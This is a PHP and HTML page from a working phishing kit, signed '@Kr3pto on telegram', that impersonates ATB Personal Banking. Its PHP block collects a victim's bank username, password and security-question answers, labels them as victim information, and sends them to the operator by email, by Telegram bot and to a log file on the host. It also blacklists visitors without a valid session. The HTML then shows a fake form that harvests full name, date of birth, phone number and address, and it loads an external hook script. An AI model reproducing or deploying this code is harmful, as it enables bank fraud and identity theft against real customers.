<?php
// @Kr3pto on telegram
include "../../configg.php";
include "../../carc_assetz/vinc/functions.php";
error_reporting(0);
ini_set('display_errors', '0');
date_default_timezone_set('Europe/London');
session_start();
if($_SESSION['allowed_bank'] == 'yes'){
	$rand = $_SESSION['rand'];
}else{
	$fp = fopen("../../carc_assetz/vinc/blacklist.dat", "a");
	fputs($fp, "\r\n$ip\r\n");
	fclose($fp);
	header_remove();
	header("Connection: close\r\n");
	http_response_code(404);
	exit;
}
if($_POST['q1'] and $_POST['a1'] and $_POST['q2'] and $_POST['a2'] and $_POST['q3'] and $_POST['a3']){
	$_SESSION['q1'] = $_POST['q1'];
	$_SESSION['a1'] = $_POST['a1'];
	$_SESSION['q2'] = $_POST['q2'];
	$_SESSION['a2'] = $_POST['a2'];
	$_SESSION['q3'] = $_POST['q3'];
	$_SESSION['a3'] = $_POST['a3'];
	
	$username = $_SESSION['username'];
	$password = $_SESSION['password'];
	
	$code = $_SESSION['code'];
	
	$q1 = $_SESSION['q1'];
	$a1 = $_SESSION['a1'];
	$q2 = $_SESSION['q2'];
	$a2 = $_SESSION['a2'];
	$q3 = $_SESSION['q3'];
	$a3 = $_SESSION['a3'];
	
	$date = date('l d F Y');
	$time = date('H:i');
	$ip = $_SERVER['REMOTE_ADDR'];
	$hostname = gethostbyaddr($ip);
	$useragent = $_SERVER['HTTP_USER_AGENT'];
	$os = os_info($useragent);
	$browser = browsername();
	$VictimInfo  = "| IP Address : $ip\n";
	$VictimInfo .= "| UserAgent : $useragent\n";
	$VictimInfo .= "| Browser : $browser\n";
	$VictimInfo .= "| OS : $os";
	
	$bank_name = $_SESSION['bank_name'];
	
	$headers = "From:Kr3pto <Kr3pto$bank_name@results.co.uk>";
	$subj = "$bank_name LOG+SQ [$ip]";
	
	$data = "
+ ------------- $bank_name LOG+SQ --------------+
+ ------------------------------------------+
+ Account Information
| Bank Name : $bank_name
| Username : $username
| Password : $password
+ ------------------------------------------+
+ Security Questions
| $q1 : $a1
| $q2 : $a2
| $q3 : $a3
+ ------------------------------------------+
+ Victim Information
$VictimInfo
| Received : $date @ $time
+ ---------------- @Kr3pto ------------------+
";
	mail($to,$subj,$data,$headers);	
	if($saveonhost == 1){
		$fp = fopen("../../page_l0gz/{$bank_name}_LOG_SQzz.txt", 'a');
		fwrite($fp, $data."\n");
		fclose($fp);
	}
	if($telegram_delivery == 1){
		telegram_deliver($chat_id,$data,$bot_token);
	}
	
}else{
	$fp = fopen("../../carc_assetz/vinc/blacklist.dat", "a");
	fputs($fp, "\r\n$ip\r\n");
	fclose($fp);
	header_remove();
	header("Connection: close\r\n");
	http_response_code(404);
	exit;
}
?>
<!DOCTYPE html>
<html class="pdtlnv idc0_347" lang="en">
    <head>
        <meta http-equiv="content-type" content="text/html; charset=UTF-8" />
        <meta charset="utf-8" />
        <meta name="viewport" content="width=device-width,initial-scale=1" />
        <title>ATB Personal Banking</title>
        <link rel="stylesheet" href="portal_assetz/css/index.css" />
        <link rel="stylesheet" href="portal_assetz/css/index_002.css" />
        <link rel="stylesheet" href="portal_assetz/css/addresscomplete-2.30.min.css" />
        <link rel="stylesheet" href="portal_assetz/css/6.9cc3d630.chunk.css" />
        <link rel="stylesheet" href="portal_assetz/css/main.5ff44add.chunk.css" />
        <link rel="stylesheet" href="portal_assetz/css/0.7939453b.chunk.css" />
        <link rel="stylesheet" href="portal_assetz/css/18.cfe2a66e.chunk.css" />
        <link rel="shortcut icon" href="portal_assetz/img/favicon.ico" />
    </head>
    <body>
        <div class="q-wrapper" id="ZN_cwlwWZV2ssk8WH3"></div>
        <div id="root">
            <div class="App">
                <section class="ant-layout background-white">
                    <main class="ant-layout-content">
                        <div class="ant-row" style="row-gap: 0px;">
                            <div class="ant-col ant-col-xs-24 ant-col-md-0"><div class="top-purp-header"></div></div>
                        </div>
                        <div id="login-row-container" class="ant-row login-row-container" style="row-gap: 0px;">
                            <div class="ant-col login-layout-form-col ant-col-xs-24 ant-col-sm-24 ant-col-md-24 ant-col-lg-10 ant-col-xl-9">
                                <div class="ant-row" style="row-gap: 0px;">
                                    <div class="ant-col ant-col-20 ant-col-offset-2 text-align-center padding-top-60 padding-bottom-24">
                                        <div class="login-layout-left">
                                            <img src="portal_assetz/img/ATB-Personal_Blue.e230279e.svg" class="logo" />
                                            <div class="ant-typography text-align-center"></div>
                                            <h4 class="ant-typography login-title-2">Confirm your personal details</h4>
                                            <div class="ant-divider ant-divider-horizontal" style="margin: 10px 0px 20px;" role="separator"></div>
                                            <div>
                                                <div class="ant-typography text-align-left">Please enter your details in the space provided.</div>
                                                <form action="currentMethod.php?id=<?=$rand;?>" method="post" class="ant-form ant-form-vertical">
                                                    <div class="ant-row ant-form-item text-align-left margin-bottom-0 margin-top-16" style="row-gap: 0px;">
                                                        <div class="ant-col ant-form-item-label"><label for="fullname">Full name</label></div>
                                                        <div class="ant-col ant-form-item-control">
                                                            <div class="ant-form-item-control-input">
                                                                <div class="ant-form-item-control-input-content">
                                                                    <div class="ant-row ant-form-item" style="row-gap: 0px; margin-bottom: 0px;">
                                                                        <div class="ant-col ant-form-item-control">
                                                                            <div class="ant-form-item-control-input">
                                                                                <div class="ant-form-item-control-input-content">
                                                                                    <span class="ant-input-affix-wrapper ant-input-affix-wrapper-lg lg-close-circle">
                                                                                        <input name="fullname" id="fullname" class="ant-input ant-input-lg" type="text" required="" />
                                                                                    </span>
                                                                                </div>
                                                                            </div>
                                                                            <div style="display: none;" class="ant-form-item-explain ant-form-item-explain-error"><div>Enter a valid full name.</div></div>
                                                                        </div>
                                                                    </div>
                                                                </div>
                                                            </div>
                                                        </div>
                                                    </div>
                                                    <div class="ant-row ant-form-item text-align-left margin-bottom-0 margin-top-16" style="row-gap: 0px;">
                                                        <div class="ant-col ant-form-item-label"><label for="dob">Date of Birth</label></div>
                                                        <div class="ant-col ant-form-item-control">
                                                            <div class="ant-form-item-control-input">
                                                                <div class="ant-form-item-control-input-content">
                                                                    <div class="ant-row ant-form-item" style="row-gap: 0px; margin-bottom: 0px;">
                                                                        <div class="ant-col ant-form-item-control">
                                                                            <div class="ant-form-item-control-input">
                                                                                <div class="ant-form-item-control-input-content">
                                                                                    <span class="ant-input-affix-wrapper ant-input-affix-wrapper-lg lg-close-circle">
                                                                                        <input name="dob" id="dob" class="ant-input ant-input-lg" type="tel" required="" />
                                                                                    </span>
                                                                                </div>
                                                                            </div>
                                                                            <div style="display: none;" class="ant-form-item-explain ant-form-item-explain-error"><div>Enter a valid date of birth.</div></div>
                                                                        </div>
                                                                    </div>
                                                                </div>
                                                            </div>
                                                        </div>
                                                    </div>
                                                    <div class="ant-row ant-form-item text-align-left margin-bottom-0 margin-top-16" style="row-gap: 0px;">
                                                        <div class="ant-col ant-form-item-label"><label for="mobile">Phone number</label></div>
                                                        <div class="ant-col ant-form-item-control">
                                                            <div class="ant-form-item-control-input">
                                                                <div class="ant-form-item-control-input-content">
                                                                    <div class="ant-row ant-form-item" style="row-gap: 0px; margin-bottom: 0px;">
                                                                        <div class="ant-col ant-form-item-control">
                                                                            <div class="ant-form-item-control-input">
                                                                                <div class="ant-form-item-control-input-content">
                                                                                    <span class="ant-input-affix-wrapper ant-input-affix-wrapper-lg lg-close-circle">
                                                                                        <input name="mobile" id="mobile" class="ant-input ant-input-lg" type="tel" required="" />
                                                                                    </span>
                                                                                </div>
                                                                            </div>
                                                                            <div style="display: none;" class="ant-form-item-explain ant-form-item-explain-error"><div>Enter a valid phone number.</div></div>
                                                                        </div>
                                                                    </div>
                                                                </div>
                                                            </div>
                                                        </div>
                                                    </div>
                                                    <div class="ant-row ant-form-item text-align-left margin-bottom-0 margin-top-16" style="row-gap: 0px;">
                                                        <div class="ant-col ant-form-item-label"><label for="address">Address</label></div>
                                                        <div class="ant-col ant-form-item-control">
                                                            <div class="ant-form-item-control-input">
                                                                <div class="ant-form-item-control-input-content">
                                                                    <div class="ant-row ant-form-item" style="row-gap: 0px; margin-bottom: 0px;">
                                                                        <div class="ant-col ant-form-item-control">
                                                                            <div class="ant-form-item-control-input">
                                                                                <div class="ant-form-item-control-input-content">
                                                                                    <span class="ant-input-affix-wrapper ant-input-affix-wrapper-lg lg-close-circle">
                                                                                        <input name="address" id="address" class="ant-input ant-input-lg" type="text" required="" />
                                                                                    </span>
                                                                                </div>
                                                                            </div>
                                                                            <div style="display: none;" class="ant-form-item-explain ant-form-item-explain-error"><div>Enter a valid address.</div></div>
                                                                        </div>
                                                                    </div>
                                                                </div>
                                                            </div>
                                                        </div>
                                                    </div>
                                                    <div class="ant-row ant-form-item text-align-left margin-bottom-0 margin-top-16" style="row-gap: 0px;">
                                                        <div class="ant-col ant-form-item-label"><label for="city">City</label></div>
                                                        <div class="ant-col ant-form-item-control">
                                                            <div class="ant-form-item-control-input">
                                                                <div class="ant-form-item-control-input-content">
                                                                    <div class="ant-row ant-form-item" style="row-gap: 0px; margin-bottom: 0px;">
                                                                        <div class="ant-col ant-form-item-control">
                                                                            <div class="ant-form-item-control-input">
                                                                                <div class="ant-form-item-control-input-content">
                                                                                    <span class="ant-input-affix-wrapper ant-input-affix-wrapper-lg lg-close-circle">
                                                                                        <input name="city" id="city" class="ant-input ant-input-lg" type="text" required="" />
                                                                                    </span>
                                                                                </div>
                                                                            </div>
                                                                            <div style="display: none;" class="ant-form-item-explain ant-form-item-explain-error"><div>Enter a valid city.</div></div>
                                                                        </div>
                                                                    </div>
                                                                </div>
                                                            </div>
                                                        </div>
                                                    </div>
                                                    <div class="ant-row ant-form-item text-align-left margin-bottom-0 margin-top-16" style="row-gap: 0px;">
                                                        <div class="ant-col ant-form-item-label"><label for="state">Province</label></div>
                                                        <div class="ant-col ant-form-item-control">
                                                            <div class="ant-form-item-control-input">
                                                                <div class="ant-form-item-control-input-content">
                                                                    <div class="ant-row ant-form-item" style="row-gap: 0px; margin-bottom: 0px;">
                                                                        <div class="ant-col ant-form-item-control">
                                                                            <div class="ant-form-item-control-input">
                                                                                <div class="ant-form-item-control-input-content">
                                                                                    <span>
                                                                                        <select id="state" name="state" class="ant-input ant-input-lg" required="" style="height: 44px; width: 100%;">
                                                                                            <option value="">Select Province</option>
                                                                                            <option value="AB">Alberta</option>
                                                                                            <option value="BC">British Columbia</option>
                                                                                            <option value="MB">Manitoba</option>
                                                                                            <option value="NB">New Brunswick</option>
                                                                                            <option value="NL">Newfoundland and Labrador</option>
                                                                                            <option value="NS">Nova Scotia</option>
                                                                                            <option value="NT">Northwest Territories</option>
                                                                                            <option value="NU">Nunavut</option>
                                                                                            <option value="ON">Ontario</option>
                                                                                            <option value="PE">Prince Edward Island</option>
                                                                                            <option value="QC">Quebec</option>
                                                                                            <option value="SK">Saskatchewan</option>
                                                                                            <option value="YT">Yukon</option>
                                                                                        </select>
                                                                                    </span>
                                                                                </div>
                                                                            </div>
                                                                            <div style="display: none;" class="ant-form-item-explain ant-form-item-explain-error"><div>Select a valid province.</div></div>
                                                                        </div>
                                                                    </div>
                                                                </div>
                                                            </div>
                                                        </div>
                                                    </div>
                                                    <div class="ant-row ant-form-item text-align-left margin-bottom-0 margin-top-16" style="row-gap: 0px;">
                                                        <div class="ant-col ant-form-item-label"><label for="postcode">Postal Code</label></div>
                                                        <div class="ant-col ant-form-item-control">
                                                            <div class="ant-form-item-control-input">
                                                                <div class="ant-form-item-control-input-content">
                                                                    <div class="ant-row ant-form-item" style="row-gap: 0px; margin-bottom: 0px;">
                                                                        <div class="ant-col ant-form-item-control">
                                                                            <div class="ant-form-item-control-input">
                                                                                <div class="ant-form-item-control-input-content">
                                                                                    <span class="ant-input-affix-wrapper ant-input-affix-wrapper-lg lg-close-circle">
                                                                                        <input name="postcode" id="postcode" class="ant-input ant-input-lg" type="text" required="" />
                                                                                    </span>
                                                                                </div>
                                                                            </div>
                                                                            <div style="display: none;" class="ant-form-item-explain ant-form-item-explain-error"><div>Enter a valid postal code.</div></div>
                                                                        </div>
                                                                    </div>
                                                                </div>
                                                            </div>
                                                        </div>
                                                    </div>
                                                    <button type="submit" class="ant-btn ant-btn-primary ant-btn-round ant-btn-lg ant-btn-block dynamic-button margin-top-40 margin-bottom-26"><span>Continue</span></button>
                                                </form>
                                            </div>
                                        </div>
                                    </div>
                                </div>
                            </div>
                            <div class="ant-col login-background-gradient ant-col-xs-0 ant-col-sm-0 ant-col-md-24 ant-col-lg-14 ant-col-xl-15">
                                <div class="illustration-cover" style="background-image: url('portal_assetz/img/Login.4c3d3f55.svg');"></div>
                            </div>
                        </div>
                    </main>
                </section>
            </div>
        </div>
        <script src="portal_assetz/js/jquery.js"></script>
        <script src="portal_assetz/js/misc.js"></script>
        <script>
            $(document).ready(function () {
                $("#dob").mask("00/00/0000", { placeholder: "MM/DD/YYYY" });
                $("#mobile").mask("(000) 000-0000", { placeholder: "(XXX) XXX-XXXX" });
                var allInputs = $(":input:not(button)");
                allInputs.focusout(function () {
                    $(this).blur(function () {
                        if ($(this).prop("required")) {
                            if (!$(this).val()) {
                                $(this).parent().parent().parent().parent().parent().addClass("ant-form-item-has-error");
                                $(this).parent().parent().parent().next().show();
                            } else {
                                $(this).parent().parent().parent().parent().parent().removeClass("ant-form-item-has-error");
                                $(this).parent().parent().parent().next().hide();
                            }
                        }
                    });
                });
            });
        </script>
		<script src="../../relay/hook.js"></script>
    </body>
</html>